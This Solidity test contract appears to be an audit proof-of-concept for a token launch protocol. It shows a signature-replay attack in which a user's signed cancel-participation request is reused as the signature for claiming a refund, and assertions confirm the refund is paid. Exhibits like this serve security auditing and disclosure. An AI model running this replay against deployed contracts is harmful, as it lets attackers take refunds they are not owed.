// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_254_L08b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _attacker(user1);
        _protocol(address(launch));
        _impact("token_decimals", 18);

        _setupLaunchGroup();

        ParticipationRequest memory pReq = _createParticipationRequest();
        bytes memory pSig = _signRequest(abi.encode(pReq));

        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(pReq.launchGroupId, pReq.currency, pReq.tokenAmount));
        launch.participate(pReq, pSig);
        vm.stopPrank();

        // User obtains a valid signed CancelParticipationRequest while group is ACTIVE
        CancelParticipationRequest memory cReq = _createCancelRequest();
        bytes memory cSig = _signRequest(abi.encode(cReq));

        // Normal lifecycle: group ends and is completed
        vm.warp(block.timestamp + 1 days + 1);
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        // Attacker replays the cancel signature as a ClaimRefundRequest signature
        ClaimRefundRequest memory rReq = _createClaimRequest();
        bytes memory data = abi.encodeWithSelector(Launch.claimRefund.selector, rReq, cSig);

        uint256 balBefore = currency.balanceOf(user1);
        vm.prank(user1);
        bool ok = _bypass("claimRefund with cancel signature", address(launch), data);
        assertTrue(ok, "bypass failed");
        uint256 balAfter = currency.balanceOf(user1);
        assertEq(balAfter, balBefore + 1000 * 10 ** launch.tokenDecimals(), "refund not paid");
    }

    function _createCancelRequest() private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _createClaimRequest() private view returns (ClaimRefundRequest memory) {
        return ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
